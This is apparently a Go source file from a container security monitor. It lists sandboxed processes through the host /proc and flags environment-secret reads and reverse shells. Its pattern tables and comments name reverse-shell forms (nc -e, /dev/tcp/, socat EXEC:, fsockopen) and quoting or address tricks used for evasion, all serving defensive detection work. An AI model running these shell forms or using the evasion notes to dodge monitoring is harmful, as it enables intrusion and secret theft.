package monitor

import (
	"context"
	"fmt"
	"math"
	"net"
	"os"
	"regexp"
	"strconv"
	"strings"
)

// CollectProcessStats collects running processes by walking the host /proc
// filtered to the container's PID namespace. Because the read happens outside
// the container, an attacker inside cannot hide processes by manipulating their
// own /proc, replacing ps, or pausing incus exec. Its container scan stops
// after the fd protocols: no part of a process read needs the network tables.
func CollectProcessStats(ctx context.Context, containerName string) (ProcessStats, error) {
	return collectProcessStats(ctx, containerName, newFdsOnlyScan(containerName))
}

// collectProcessStats collects the processes with scan as the poll's shared
// container scan.
func collectProcessStats(ctx context.Context, containerName string, scan *containerScan) (ProcessStats, error) {
	processes, err := collectProcessesViaHostProc(ctx, containerName)
	if err != nil {
		return ProcessStats{Available: false}, fmt.Errorf("process monitoring unavailable: %w", err)
	}

	for i := range processes {
		processes[i].EnvAccess = checkEnvAccess(processes[i].Command)
	}
	markSocketShells(ctx, scan, processes)
	return ProcessStats{
		Available:  true,
		TotalCount: len(processes),
		Processes:  processes,
	}, nil
}

// collectProcessesViaHostProc is the host /proc walk of the container's
// processes. Same-package tests replace it: the real walk needs a running
// container's cgroup.
var collectProcessesViaHostProc = hostProcProcesses

// hostProcProcesses walks the host /proc directory and returns all
// processes that belong to the container's cgroup subtree. Using cgroup
// membership avoids the ptrace permission required to read /proc/<pid>/ns/pid
// symlinks (which restricts namespace-inode comparison to root or
// CAP_SYS_PTRACE). /proc/<pid>/cgroup is world-readable on Linux. This also
// naturally covers processes that create nested PID namespaces inside the
// container via unshare -p.
func hostProcProcesses(ctx context.Context, containerName string) ([]Process, error) {
	rawPath, err := GetCgroupPath(ctx, containerName)
	if err != nil {
		if ctx.Err() != nil {
			return nil, ctx.Err()
		}
		return nil, fmt.Errorf("could not resolve container cgroup path: %w", err)
	}

	// GetCgroupPath may return the init process's sub-scope (e.g. /init.scope)
	// when falling back to incus info. Strip it so the prefix match covers all
	// processes in the container, not just init.scope — same strip
	// CollectResourceStats uses so both views agree on the container root.
	cgroupPath := stripSystemdScopeSuffix(rawPath)

	// /proc/<pid>/cgroup lines use paths relative to /sys/fs/cgroup.
	// e.g. "0::/incus.monitor/coi-abc123-1"
	const cgroupMount = "/sys/fs/cgroup"
	relCgroup := strings.TrimPrefix(cgroupPath, cgroupMount)
	if relCgroup == cgroupPath {
		return nil, fmt.Errorf("unexpected cgroup path format (no %s prefix): %s", cgroupMount, cgroupPath)
	}

	entries, err := os.ReadDir("/proc")
	if err != nil {
		return nil, fmt.Errorf("could not read /proc: %w", err)
	}

	var processes []Process
	for _, entry := range entries {
		if ctx.Err() != nil {
			return nil, ctx.Err()
		}
		if !entry.IsDir() {
			continue
		}
		pid, err := strconv.Atoi(entry.Name())
		if err != nil {
			continue // not a PID directory
		}

		cgroupData, err := os.ReadFile(fmt.Sprintf("/proc/%d/cgroup", pid))
		if err != nil || !processBelongsToContainerCgroup(string(cgroupData), relCgroup) {
			continue
		}

		proc, err := readProcessFromProc(pid)
		if err != nil {
			continue
		}
		processes = append(processes, proc)
	}

	// A running container must have at least its init process visible. Zero
	// results indicate a cgroup mismatch or permission problem rather than a
	// genuinely empty container.
	if len(processes) == 0 {
		return nil, fmt.Errorf("no processes found in container cgroup %s — cgroup path mismatch or hidepid", relCgroup)
	}

	return processes, nil
}

// processBelongsToContainerCgroup reports whether the /proc/<pid>/cgroup
// content places the process inside the container's cgroup subtree.
// Cgroup v2 format: "0::<relative-path>"
func processBelongsToContainerCgroup(cgroupContent, containerRelCgroup string) bool {
	for _, line := range strings.Split(cgroupContent, "\n") {
		rel, ok := strings.CutPrefix(line, "0::")
		if ok && inCgroupSubtree(strings.TrimSpace(rel), containerRelCgroup) {
			return true
		}
	}
	return false
}

// readProcessFromProc reads /proc/<pid>/status and /proc/<pid>/cmdline to build
// a Process. The PID here is the host-side PID.
func readProcessFromProc(pid int) (Process, error) {
	statusData, err := os.ReadFile(fmt.Sprintf("/proc/%d/status", pid))
	if err != nil {
		return Process{}, err
	}

	name, ppid, uid, _ := parseStatusFields(string(statusData))

	command := name
	var argv []string
	if cmdlineData, err := os.ReadFile(fmt.Sprintf("/proc/%d/cmdline", pid)); err == nil && len(cmdlineData) > 0 {
		argv = splitCmdline(cmdlineData)
		command = strings.Join(argv, " ")
	}

	return Process{
		PID:  pid,
		PPID: ppid,
		// User is the real (host-side) UID as a decimal string. Unlike the
		// old incus exec ps aux path, this is numeric rather than a username.
		User:    strconv.Itoa(uid),
		Command: command,
		Argv:    argv,
		Name:    name,
	}, nil
}

// parseStatusFields extracts Name, PPid, real Uid and the PID one namespace
// below the host's (the second NSpid entry, 0 if none) from /proc/<pid>/status
// content. Kept separate so it can be unit-tested without a live /proc.
func parseStatusFields(status string) (name string, ppid, uid, nsPID int) {
	for _, line := range strings.Split(status, "\n") {
		fields := strings.Fields(line)
		if len(fields) < 2 {
			continue
		}
		switch fields[0] {
		case "Name:":
			name = fields[1]
		case "PPid:":
			ppid, _ = strconv.Atoi(fields[1])
		case "Uid:":
			uid, _ = strconv.Atoi(fields[1]) // real UID is the first field
		case "NSpid:":
			if len(fields) > 2 {
				nsPID, _ = strconv.Atoi(fields[2])
			}
		}
	}
	return
}

// splitCmdline splits the null-delimited bytes of /proc/<pid>/cmdline into
// its argv words, keeping each word's own spaces. Kept separate so it can be
// unit-tested.
func splitCmdline(data []byte) []string {
	trimmed := strings.TrimRight(string(data), "\x00")
	if trimmed == "" {
		return nil
	}
	return strings.Split(trimmed, "\x00")
}

// checkEnvAccess checks if a command is likely accessing environment variables
func checkEnvAccess(command string) bool {
	// Check for common environment-scanning commands
	envCommands := []string{
		"env",
		"printenv",
		"set",
		"export",
	}

	cmdLower := strings.ToLower(command)

	// Check if command is exactly one of the env commands
	for _, envCmd := range envCommands {
		if strings.HasPrefix(cmdLower, envCmd+" ") || cmdLower == envCmd {
			return true
		}
	}

	// Check for grep/awk/sed parsing environment variables with secret-related keywords
	secretKeywords := []string{"api", "key", "password", "secret", "token", "credential", "auth"}
	if strings.Contains(cmdLower, "grep") || strings.Contains(cmdLower, "awk") || strings.Contains(cmdLower, "sed") {
		for _, keyword := range secretKeywords {
			if strings.Contains(cmdLower, keyword) {
				return true
			}
		}
	}

	// Check for /proc/*/environ access via any tool
	if strings.Contains(cmdLower, "/proc/") && strings.Contains(cmdLower, "environ") {
		return true
	}

	// Check for language-specific environment access patterns
	langEnvPatterns := []string{
		// Python: os.environ, os.getenv
		"os.environ",
		"os.getenv",
		// Node.js: process.env
		"process.env",
		// Ruby: ENV[
		"env[",
		// awk ENVIRON array
		"environ[",
	}
	for _, pattern := range langEnvPatterns {
		if strings.Contains(cmdLower, pattern) {
			return true
		}
	}

	// Check for binary tools reading /proc/*/environ
	procEnvTools := []string{
		"strings /proc",
		"xxd /proc",
		"hexdump /proc",
		"xargs",
	}
	for _, tool := range procEnvTools {
		if strings.Contains(cmdLower, tool) && strings.Contains(cmdLower, "environ") {
			return true
		}
	}

	// Check for xargs specifically reading null-delimited environ files
	if strings.Contains(cmdLower, "xargs") && strings.Contains(cmdLower, "/proc/") {
		return true
	}

	return false
}

// Reverse-shell pattern classes. The class determines how Analyze escalates a
// match and lets operators downgrade the ambiguous class via the #842
// `[monitoring] reverse_shell_one_liners` knob without weakening the rest.
const (
	// ReverseShellClassStrong is the default: unambiguous reverse-shell
	// indicators (nc -e, /dev/tcp/, socat EXEC:, fsockopen, an interactive
	// shell, ...). Always CRITICAL — not affected by the one-liner knob,
	// except a Python one-liner that shows loopback addresses only (see
	// ProcessThreat.PythonLoopback).
	ReverseShellClassStrong = ""
	// ReverseShellClassOneLiner is an interpreter one-liner invocation
	// (python -c, python3 -c, perl -e, ruby -e, php -r). These fire ONLY when
	// the command also carries a real network indicator (see isNetworkRelated),
	// but they remain the most false-positive-prone class for coding agents, so
	// the reverse_shell_one_liners knob can downgrade them to "warn" or "off".
	ReverseShellClassOneLiner = "oneliner"
)

// stdioTCPSocketPattern is the Pattern of a shell flagged by its file
// descriptors rather than its command line (see markSocketShells).
const stdioTCPSocketPattern = "shell stdio on tcp socket"

// DetectReverseShells checks processes for reverse shell indicators
func DetectReverseShells(processes []Process) []ProcessThreat {
	var threats []ProcessThreat

	reverseShellPatterns := []struct {
		pattern    string
		indicators []string
		class      string
	}{
		// Netcat reverse shells
		{"nc -e", []string{"netcat with exec"}, ReverseShellClassStrong},
		{"nc.traditional -e", []string{"netcat with exec"}, ReverseShellClassStrong},
		{"ncat -e", []string{"ncat with exec"}, ReverseShellClassStrong},
		{"nc.openbsd -e", []string{"netcat with exec"}, ReverseShellClassStrong},

		// Bash/sh reverse shells
		{"bash -i", []string{"interactive bash"}, ReverseShellClassStrong},
		{"sh -i", []string{"interactive shell"}, ReverseShellClassStrong},
		// A pattern matches only at the start of a program name (see
		// commandScope), so each interactive shell is listed by name.
		{"zsh -i", []string{"interactive shell"}, ReverseShellClassStrong},
		{"ksh -i", []string{"interactive shell"}, ReverseShellClassStrong},
		{"dash -i", []string{"interactive shell"}, ReverseShellClassStrong},
		{"ash -i", []string{"interactive shell"}, ReverseShellClassStrong},
		{"fish -i", []string{"interactive shell"}, ReverseShellClassStrong},
		{"csh -i", []string{"interactive shell"}, ReverseShellClassStrong},
		{"tcsh -i", []string{"interactive shell"}, ReverseShellClassStrong},
		{"mksh -i", []string{"interactive shell"}, ReverseShellClassStrong},
		{"oksh -i", []string{"interactive shell"}, ReverseShellClassStrong},
		{"lksh -i", []string{"interactive shell"}, ReverseShellClassStrong},
		{"posh -i", []string{"interactive shell"}, ReverseShellClassStrong},
		{"yash -i", []string{"interactive shell"}, ReverseShellClassStrong},
		{"rbash -i", []string{"interactive shell"}, ReverseShellClassStrong},
		{"/dev/tcp/", []string{"bash tcp redirect"}, ReverseShellClassStrong},
		{"/dev/udp/", []string{"bash udp redirect"}, ReverseShellClassStrong},

		// Python reverse shells — `python -c` / `python3 -c` are the ambiguous
		// one-liner form; `socket.socket` is an unambiguous socket indicator.
		{"python -c", []string{"python one-liner"}, ReverseShellClassOneLiner},
		{"python3 -c", []string{"python one-liner"}, ReverseShellClassOneLiner},
		{"socket.socket", []string{"python socket"}, ReverseShellClassStrong},

		// Perl reverse shells
		{"perl -e", []string{"perl one-liner"}, ReverseShellClassOneLiner},
		{"perl -MIO", []string{"perl IO module"}, ReverseShellClassStrong},

		// PHP reverse shells
		{"php -r", []string{"php one-liner"}, ReverseShellClassOneLiner},
		{"fsockopen", []string{"php socket"}, ReverseShellClassStrong},

		// Ruby reverse shells
		{"ruby -rsocket", []string{"ruby socket"}, ReverseShellClassStrong},
		{"ruby -e", []string{"ruby one-liner"}, ReverseShellClassOneLiner},

		// Socat reverse shells
		{"socat", []string{"socat"}, ReverseShellClassStrong},
		{"EXEC:", []string{"socat exec"}, ReverseShellClassStrong},
		// SYSTEM: is socat's sh -c twin of EXEC:. Unlike EXEC: the bare token is
		// too common elsewhere (kube-system:, log text), so it only counts on a
		// socat command line — see reverseShellNeedsSocat.
		{"SYSTEM:", []string{"socat system"}, ReverseShellClassStrong},

		// PowerShell reverse shells (if Wine/mono present)
		{"powershell", []string{"powershell"}, ReverseShellClassStrong},
		{"System.Net.Sockets", []string{"dotnet sockets"}, ReverseShellClassStrong},
	}

	for _, proc := range processes {
		cmdLower := strings.ToLower(proc.Command)

		// The interpreter one-liner patterns (python -c, perl -e, ruby -e,
		// php -r, ...) are only a threat when the command actually carries a
		// network indicator. Require a real one — a socket/tcp/udp keyword, an
		// IP, or a host:port endpoint — NOT a bare ':' (issue #842): agent Bash
		// tools wrap commands in a shell-snapshot line and quote code that
		// almost always contains ':' (PATH entries like /usr/bin:/bin, dict
		// literals like {"k": v}, URLs, log text), so a bare-':' check turned
		// every agent-run `python -c` / `perl -e` / `ruby -e` / `php -r` into a
		// kill-on-sight false positive.
		networkRelated := isNetworkRelated(cmdLower)

		scope := newCommandScope(proc)

		// Pick the strongest matching pattern rather than the first one in the
		// table. A command that matches an interpreter one-liner (downgradeable
		// via the reverse_shell_one_liners knob) AND an unambiguous indicator
		// (socket.socket, fsockopen, EXEC:, ...) must be classified STRONG, so
		// the knob can never downgrade a genuine reverse shell that carries an
		// always-critical indicator. Without this, table order + first-match
		// would tag `php -r $s=fsockopen(...)` as a one-liner and "off"/"warn"
		// would suppress it (code-review #842).
		matched := -1
		for i := range reverseShellPatterns {
			p := &reverseShellPatterns[i]
			pat := strings.ToLower(p.pattern)
			if reverseShellAnywhere[p.pattern] {
				if !containsAtTokenStart(cmdLower, pat) {
					continue
				}
			} else if !scope.contains(pat) {
				continue
			}
			// Generic tool names (socat, powershell) are not evidence on their
			// own — `apt-get install socat` or `rg -i powershell docs/` must not
			// auto-kill the container. They need a network indicator like the
			// one-liners; the real attack forms still trip the self-sufficient
			// patterns (EXEC:, System.Net.Sockets) regardless.
			if reverseShellNeedsNetwork[p.pattern] && !networkRelated {
				continue
			}
			if reverseShellNeedsSocat[p.pattern] && !looksLikeSocat(cmdLower) {
				continue
			}
			if refine, ok := reverseShellRefine[p.pattern]; ok && !refine(proc, cmdLower) {
				continue
			}
			// The network-indicator gate constrains ONLY the ambiguous
			// interpreter one-liner class (#842). Strong/unambiguous patterns
			// (nc -e, socat, EXEC:, /dev/tcp/, an interactive shell,
			// socket.socket, ...) are self-sufficient evidence and never require
			// corroboration — a bare `socat EXEC:bash` carries no sock/tcp/IP
			// token yet is unmistakably a reverse shell (code-review #842: the
			// removed bare-':' check had been the only thing catching it).
			if p.class == ReverseShellClassOneLiner && !networkRelated {
				continue
			}
			if matched < 0 {
				matched = i
			}
			if p.class == ReverseShellClassStrong {
				matched = i
				break // strong wins outright — stop looking
			}
		}
		// A shell on a TCP socket is always strong evidence: it replaces a
		// one-liner match so the one-liner knob cannot downgrade it.
		if proc.StdioTCPSocket && (matched < 0 || reverseShellPatterns[matched].class != ReverseShellClassStrong) {
			threats = append(threats, ProcessThreat{
				PID:        proc.PID,
				Command:    proc.Command,
				User:       proc.User,
				Pattern:    stdioTCPSocketPattern,
				Indicators: []string{"shell stdin/stdout on a TCP socket"},
				Class:      ReverseShellClassStrong,
			})
			continue
		}
		if matched >= 0 {
			p := reverseShellPatterns[matched]
			threats = append(threats, ProcessThreat{
				PID:        proc.PID,
				Command:    proc.Command,
				User:       proc.User,
				Pattern:    p.pattern,
				Indicators: p.indicators,
				Class:      p.class,
				// A process whose stdin or stdout is already a TCP socket carries
				// evidence of its own, so the loopback level is not for it: the
				// command line naming only this machine says nothing once a
				// socket is open on the shell's own file descriptors.
				PythonLoopback: !proc.StdioTCPSocket && scope.pythonCode &&
					pythonPatterns[p.pattern] && isLoopbackPython(cmdLower),
			})
		}
	}

	return threats
}

// reverseShellAnywhere lists patterns matched in the whole command line
// rather than its commandScope: a shell opens /dev/tcp in a redirection, which
// can follow any word. shellDevNetEndpoint limits them to shell processes.
var reverseShellAnywhere = map[string]bool{
	"/dev/tcp/": true,
	"/dev/udp/": true,
}

// reverseShellNeedsNetwork lists STRONG patterns that are only bare tool names:
// they stay always-critical when they fire, but only fire alongside a network
// indicator (see isNetworkRelated), exactly like the one-liner class.
var reverseShellNeedsNetwork = map[string]bool{
	"socat":      true,
	"powershell": true,
}

// reverseShellNeedsSocat lists socat address keywords that are self-sufficient
// evidence only on a socat command line. They fire regardless of a network
// indicator, so `socat OPENSSL:attacker:443 SYSTEM:sh` (dotless host, decimal
// or IPv6 address) is still caught — while `rg "exec:" src/` is not.
var reverseShellNeedsSocat = map[string]bool{
	"EXEC:":   true,
	"SYSTEM:": true,
}

// pythonPatterns lists the reverse-shell patterns that name Python. A match on
// one of them, on a command line that runs Python with an inline-code option,
// is the one isLoopbackPython reads: `python -c` probing a local dev server is
// the false alarm the loopback level is for.
var pythonPatterns = map[string]bool{
	"python -c":     true,
	"python3 -c":    true,
	"socket.socket": true,
}

// socatNetAddrRe matches a socat network address with a real endpoint — a
// connecting address (TCP:host:port, TCP4-CONNECT:, UDP-SENDTO:, OPENSSL:,
// SSL:) or a listening one (TCP-LISTEN:port, TCP-L:, UDP-RECVFROM:,
// OPENSSL-LISTEN:, SSL-L:), with numeric or service-name ports. socat strips
// a matched quote pair anywhere in the address, so a renamed binary using
// tcp:"h":'p', tcp:127."0.0".1:p or "tcp":h:p must alert like the bare form;
// a mismatched pair matches nothing. The host and port carry their quote pairs
// in the pattern; the keyword is read after stripSocatEscapes, at the call
// sites and per word, because a fixed keyword cannot carry a quote pair or a
// backslash escape. A quoted part carries no ':' outside brackets: socat reads
// a quoted ':' as host data, which leaves the address without a port and
// connects nothing. The address shape keeps it off look-alike words — a
// Kubernetes `tcpSocket:` key, `rg "tcp:|exec:"`, or a URL such as
// tcp://docker:2375 (socat addresses never contain "//").
var socatNetAddrRe = regexp.MustCompile(
	`(?:^|[\s'"])(?:(?:tcp|udp|sctp)[46]?(?:-connect|-sendto|-datagram)?|openssl(?:-connect)?|ssl):` +
		`(?:(?:\[[^\]]+\]|"\[[^\]]+\]"|'\[[^\]]+\]'|[^\s:,'"\[/]|"[^\s:,'"\[/]*"|'[^:,'"\[/\s]*')+):` +
		`(?:[a-z0-9-]|"[a-z0-9-]*"|'[a-z0-9-]*')+` +
		`|(?:^|[\s'"])(?:(?:tcp|udp|sctp)[46]?-(?:listen|l|recvfrom|recv)|openssl-listen|ssl-l):` +
		`(?:[a-z0-9-]|"[a-z0-9-]*"|'[a-z0-9-]*')+`)

// stripSocatEscapes removes the quoting and escape characters socat strips
// from an address: matched "..." or '...' pairs from anywhere in the address
// ("tcp":host:port, t"cp":... and "exec":sh reach the same endpoint as the
// bare form) and backslash escapes. A backslash drops itself and keeps the
// byte behind it, so an escaped quote stays in the word and does not pair.
// socat decodes \t, \n and friends to one control byte and keeps any other
// escaped byte as itself, but the monitor reads the line lower-cased, where
// \T — which socat runs as a plain T — cannot be told from \t, so every
// backslash is dropped here: spellings socat refuses, such as \tcp: or
// sys\tem:, alert along with the working \TCP: and s\ystem: forms, because a
// missed reverse shell costs more than an alert on a command socat refuses.
// Quote pairs are taken left to right per quote character, so an unmatched
// quote is left in place and a mismatched pair still matches nothing. The
// keyword and exec checks run on the stripped form because a fixed keyword
// cannot carry a quote pair or an escape in the pattern the way the
// free-form host and port parts do.
func stripSocatEscapes(s string) string {
	if !strings.ContainsAny(s, "\"'\\") {
		return s
	}
	drop := make([]bool, len(s))
	esc := make([]bool, len(s))
	for i := 0; i < len(s); i++ {
		if s[i] == '\\' {
			drop[i] = true
			if i+1 < len(s) {
				esc[i+1] = true
				i++
			}
		}
	}
	for _, q := range []byte{'"', '\''} {
		start := -1
		for i := 0; i < len(s); i++ {
			if s[i] != q || esc[i] {
				continue
			}
			if start < 0 {
				start = i
			} else {
				drop[start], drop[i], start = true, true, -1
			}
		}
	}
	var b strings.Builder
	b.Grow(len(s))
	for i := 0; i < len(s); i++ {
		if !drop[i] {
			b.WriteByte(s[i])
		}
	}
	return b.String()
}

// stripSocatEscapesWords strips socat's quote pairs and backslash escapes from
// each whitespace-word of a command line separately, the way socat strips them
// within one address argument. Stripping per word, not over the whole line,
// keeps a quote in another word — argv0, an option value — from pairing with
// an address quote across the word boundary and mangling the address out of
// recognition.
func stripSocatEscapesWords(s string) string {
	if !strings.ContainsAny(s, "\"'\\") {
		return s
	}
	words := strings.Fields(s)
	for i, w := range words {
		words[i] = stripSocatEscapes(w)
	}
	return strings.Join(words, " ")
}

// looksLikeSocat reports whether cmdLower is a socat invocation: the socat
// binary by name, or — for a copied/renamed binary (`/tmp/x tcp:h:p exec:sh`)
// — a socat network address alongside the EXEC:/SYSTEM: address. The address
// is read with socat's quote pairs and backslash escapes stripped per word, so
// a quoted or escaped keyword matches and a quote elsewhere in the line does
// not hide the address.
func looksLikeSocat(cmdLower string) bool {
	return containsAtTokenStart(cmdLower, "socat") ||
		socatNetAddrRe.MatchString(stripSocatEscapesWords(cmdLower))
}

// reverseShellRefine narrows patterns whose literal text is also common in
// benign commands: the pattern only counts when its predicate holds. Searching
// for /dev/tcp/ (grep, rg) or loading IO::File must not kill the container.
var reverseShellRefine = map[string]func(proc Process, cmdLower string) bool{
	"/dev/tcp/": shellDevNetEndpoint,
	"/dev/udp/": shellDevNetEndpoint,
	"perl -MIO": func(_ Process, cmdLower string) bool { return perlLoadsIOSocket(cmdLower) },
}

// containsAtTokenStart reports whether pat occurs in s at the start of a token,
// i.e. not glued to a preceding letter, digit, underscore, '.' or '-'. Plain
// substring matching flagged benign commands: `rsync -e ssh` contains "nc -e",
// `ssh -i key host` and `./setup.sh -i` contain "sh -i". A path prefix still
// counts as a token boundary, so `/usr/bin/nc -e` and `/bin/sh -i` keep matching.
func containsAtTokenStart(s, pat string) bool {
	for from := 0; ; {
		i := strings.Index(s[from:], pat)
		if i < 0 {
			return false
		}
		i += from
		if i == 0 || !isTokenGlue(s[i-1]) {
			return true
		}
		from = i + 1
	}
}

// isTokenGlue reports whether b, directly before a pattern, makes it part of a
// longer token (a name like kube-sh or setup.sh) rather than its own word.
func isTokenGlue(b byte) bool {
	return isWordByte(b) || b == '.' || b == '-'
}

func isWordByte(b byte) bool {
	return b == '_' || (b >= 'a' && b <= 'z') || (b >= 'A' && b <= 'Z') || (b >= '0' && b <= '9')
}

// hostPortRe matches an explicit network endpoint — an IPv4 address or a
// dotted hostname (needs a TLD-like final label) followed by ':' and a numeric
// port. Requiring a dot in the host is what keeps it from matching dict
// literals ({"k":1}), "hello: world", or PATH fragments (/usr/bin:/bin), which
// is the whole point of #842's fix.
var hostPortRe = regexp.MustCompile(`(?:\d{1,3}(?:\.\d{1,3}){3}|[a-z0-9][a-z0-9-]*(?:\.[a-z0-9-]+)+):\d{1,5}\b`)

// isNetworkRelated reports whether a reverse-shell candidate command actually
// carries a network indicator. It deliberately does NOT treat a bare ':' as an
// indicator, nor a bare "connect" substring — both fire on benign agent
// one-liners (e.g. db.connect(), a PATH with ':') and re-open issue #842. Real
// reverse shells in these interpreters always carry a socket/tcp/udp keyword,
// an IP, or a host:port endpoint alongside any connect() call.
//
// "socket"/"fsockopen"/"sockaddr" rather than a bare "sock": the latter matched
// docker.sock and $SSH_AUTH_SOCK in ordinary agent commands. Loopback
// endpoints (an agent health-checking its own dev server at 127.0.0.1:8000)
// and source locations (file.py:12) are not network indicators either.
func isNetworkRelated(cmdLower string) bool {
	return strings.Contains(cmdLower, "socket") || // socket.socket, tcpsocket, IO::Socket, ...
		strings.Contains(cmdLower, "fsockopen") ||
		strings.Contains(cmdLower, "sockaddr") ||
		strings.Contains(cmdLower, "tcp") ||
		strings.Contains(cmdLower, "udp") ||
		containsIPPattern(cmdLower) ||
		containsRemoteHostPort(cmdLower)
}

// sourceFileExts are extensions that make "name.ext:NN" a file:line reference
// (compiler output, grep -n, stack traces) rather than a host:port endpoint.
var sourceFileExts = map[string]bool{
	"py": true, "js": true, "ts": true, "tsx": true, "jsx": true, "mjs": true,
	"go": true, "rb": true, "rs": true, "sh": true, "c": true, "h": true,
	"cc": true, "cpp": true, "hpp": true, "java": true, "kt": true, "php": true,
	"pl": true, "md": true, "txt": true, "json": true, "yaml": true, "yml": true,
	"toml": true, "lock": true, "log": true, "html": true, "css": true,
	"sql": true, "cfg": true, "ini": true, "conf": true, "xml": true, "csv": true,
}

// containsRemoteHostPort reports whether cmdLower has a hostPortRe endpoint
// that is neither loopback nor a file:line reference.
func containsRemoteHostPort(cmdLower string) bool {
	for _, host := range hostPortHosts(cmdLower) {
		if !isLoopbackHost(host) {
			return true
		}
	}
	return false
}

// hostPortHosts returns the host of every hostPortRe endpoint in a command
// line, leaving out the ones that are a file:line reference.
func hostPortHosts(cmdLower string) []string {
	var hosts []string
	for _, m := range hostPortRe.FindAllString(cmdLower, -1) {
		host := m[:strings.LastIndexByte(m, ':')]
		if hostIsFileName(host) {
			continue
		}
		hosts = append(hosts, host)
	}
	return hosts
}

// hostIsFileName reports whether the host of an endpoint is a source or data
// file given with a line number (compiler output, grep -n, a stack trace)
// rather than a machine to reach.
func hostIsFileName(host string) bool {
	dot := strings.LastIndexByte(host, '.')
	return dot >= 0 && sourceFileExts[host[dot+1:]]
}

// isLoopbackHost reports whether host names this machine. A connection there
// can't reach an attacker, so it is not reverse-shell evidence. Only exact
// names count — "localhost", a loopback/unspecified IP literal, or a numeric
// IPv4 shorthand the resolver treats as loopback (127.1, 0) — never a prefix:
// a DNS name such as 127.0.0.1.evil.com resolves wherever its owner wants.
func isLoopbackHost(host string) bool {
	host = strings.TrimSuffix(strings.TrimPrefix(host, "["), "]")
	if host == "localhost" || host == "localhost." {
		return true
	}
	ip := literalHostIP(host)
	return ip != nil && (ip.IsLoopback() || ip.IsUnspecified())
}

// isStrictLoopbackHost reports whether host is a literal address of this
// machine alone: "localhost" or a loopback IP (127.0.0.0/8, ::1), also in a
// numeric IPv4 shorthand (127.1). Unlike isLoopbackHost the unspecified
// addresses (0.0.0.0, ::, 0) are not loopback: a listener bound to one
// answers on every interface, so it can reach an attacker.
func isStrictLoopbackHost(host string) bool {
	host = strings.TrimSuffix(strings.TrimPrefix(host, "["), "]")
	if host == "localhost" || host == "localhost." {
		return true
	}
	ip := literalHostIP(host)
	return ip != nil && ip.IsLoopback()
}

// literalHostIP parses host as a literal IP address: a standard form
// (net.ParseIP) or an inet_aton shorthand (127.1, 0x7f.1, 0). It returns nil
// for a name and for a shorthand that inet_aton would reject (127.0.0.256,
// 127.): the resolver looks such a string up as a name and it may resolve
// anywhere.
func literalHostIP(host string) net.IP {
	if ip := net.ParseIP(host); ip != nil {
		return ip
	}
	if v, ok := inetAton(host); ok {
		return net.IPv4(byte(v>>24), byte(v>>16), byte(v>>8), byte(v)) //nolint:gosec // G115: v is a full IPv4 address, each shift extracts one octet
	}
	return nil
}

// inetAtonPartRe is one inet_aton number: decimal, octal or 0x-hex.
var inetAtonPartRe = regexp.MustCompile(`^(?:0[xX][0-9a-fA-F]+|[0-9]+)$`)

// inetAton parses an IPv4 address the way glibc's inet_aton does: 1-4 dotted
// parts, each decimal, octal (leading 0) or hex (0x); the last part fills the
// remaining bytes. ok=false for anything inet_aton would reject.
func inetAton(s string) (uint32, bool) {
	parts := strings.Split(s, ".")
	if len(parts) > 4 {
		return 0, false
	}
	vals := make([]uint64, len(parts))
	for i, p := range parts {
		if !inetAtonPartRe.MatchString(p) {
			return 0, false // also rejects Go-only 0b/0o/_ forms ParseUint takes
		}
		v, err := strconv.ParseUint(p, 0, 32) // base 0: 0x.. hex, 0.. octal
		if err != nil {
			return 0, false
		}
		vals[i] = v
	}
	last := len(vals) - 1
	for _, v := range vals[:last] {
		if v > 255 {
			return 0, false
		}
	}
	if vals[last] >= 1<<(8*(4-last)) {
		return 0, false
	}
	out := vals[last]
	for i, v := range vals[:last] {
		out |= v << (8 * (3 - i))
	}
	if out > math.MaxUint32 { // unreachable given the part limits above
		return 0, false
	}
	return uint32(out), true
}

// devNetEndpointNonLoopback reports whether cmdLower opens (or may open) a
// bash /dev/tcp or /dev/udp connection to anything but this machine.
//
// It works by elimination, because bash connects through far more syntax
// than a pattern can enumerate — quotes anywhere ("1.2.3.4"/"4444", empty
// quote pairs), variables and command substitution ($H, $(echo h),
// `echo 4444`), service names as ports (/https), any redirect operator. An
// occurrence is ignored only when it is clearly harmless:
//   - nothing follows the prefix: a mention (grep -rn /dev/tcp/ docs,
//     rg "/dev/tcp/");
//   - a literal loopback host: a probe of the agent's own services
//     (</dev/tcp/localhost/5432, /dev/tcp/127.1/$PORT).
//
// Every other occurrence counts.
func devNetEndpointNonLoopback(cmdLower string) bool {
	for _, dev := range []string{"/dev/tcp/", "/dev/udp/"} {
		for from := 0; ; {
			i := strings.Index(cmdLower[from:], dev)
			if i < 0 {
				break
			}
			from += i + len(dev)
			// The endpoint runs to the next whitespace or command separator;
			// quotes are dropped, as bash concatenates quoted pieces.
			tail := cmdLower[from:]
			if end := strings.IndexAny(tail, " \t\n;|&<>()"); end >= 0 {
				tail = tail[:end]
			}
			tail = strings.NewReplacer(`\"`, "", `\'`, "", `"`, "", "'", "").Replace(tail)
			if tail == "" {
				continue // a bare mention, no endpoint
			}
			host, port, _ := strings.Cut(tail, "/")
			// Only the HOST must be literal: bash splits the path at the first
			// '/' after the host, so a variable port ($PORT, ${PORT:-8080})
			// can't redirect a literal loopback host anywhere else.
			hostLiteral := !strings.ContainsAny(host, "$`{}\\")
			if hostLiteral && port != "" && isLoopbackHost(host) {
				continue // a probe of a local service
			}
			return true
		}
	}
	return false
}

// shellArgv0 lists the shells whose command lines can open /dev/tcp|udp
// connections (bash, plus shells that implement or emulate the redirection).
var shellArgv0 = map[string]bool{
	"bash": true, "sh": true, "dash": true, "zsh": true, "ksh": true, "mksh": true,
	"ash": true, "busybox": true, "rbash": true, "lksh": true, "oksh": true,
	"yash": true, "posh": true,
}

// shellDevNetEndpoint applies devNetEndpointNonLoopback only to shell
// processes: /dev/tcp is a shell feature, so the path inside another
// program's arguments (git commit -m, grep, sed, rg) is text, not a socket.
// The agent's own `bash -c "<command>"` wrapper is still a shell, so a mention
// inside a command it runs can still match; scoping cuts these down without a
// full shell parser.
func shellDevNetEndpoint(proc Process, cmdLower string) bool {
	return isShellProcess(proc, cmdLower) && devNetEndpointNonLoopback(cmdLower)
}

// isShellProcess reports whether the process is a shell. argv[0] is set by the
// process itself, so the kernel's process name (Name, from the executable) is
// checked too; argv[0] is normalized for the login-shell form ("-bash") and
// leading whitespace.
func isShellProcess(proc Process, cmdLower string) bool {
	arg0 := strings.TrimLeft(cmdLower, " \t\n")
	if i := strings.IndexAny(arg0, " \t\n"); i >= 0 {
		arg0 = arg0[:i]
	}
	return shellArgv0[programName(arg0)] || shellArgv0[programName(proc.Name)]
}

// programName normalizes argv[0] or a kernel process name for a lookup: lower
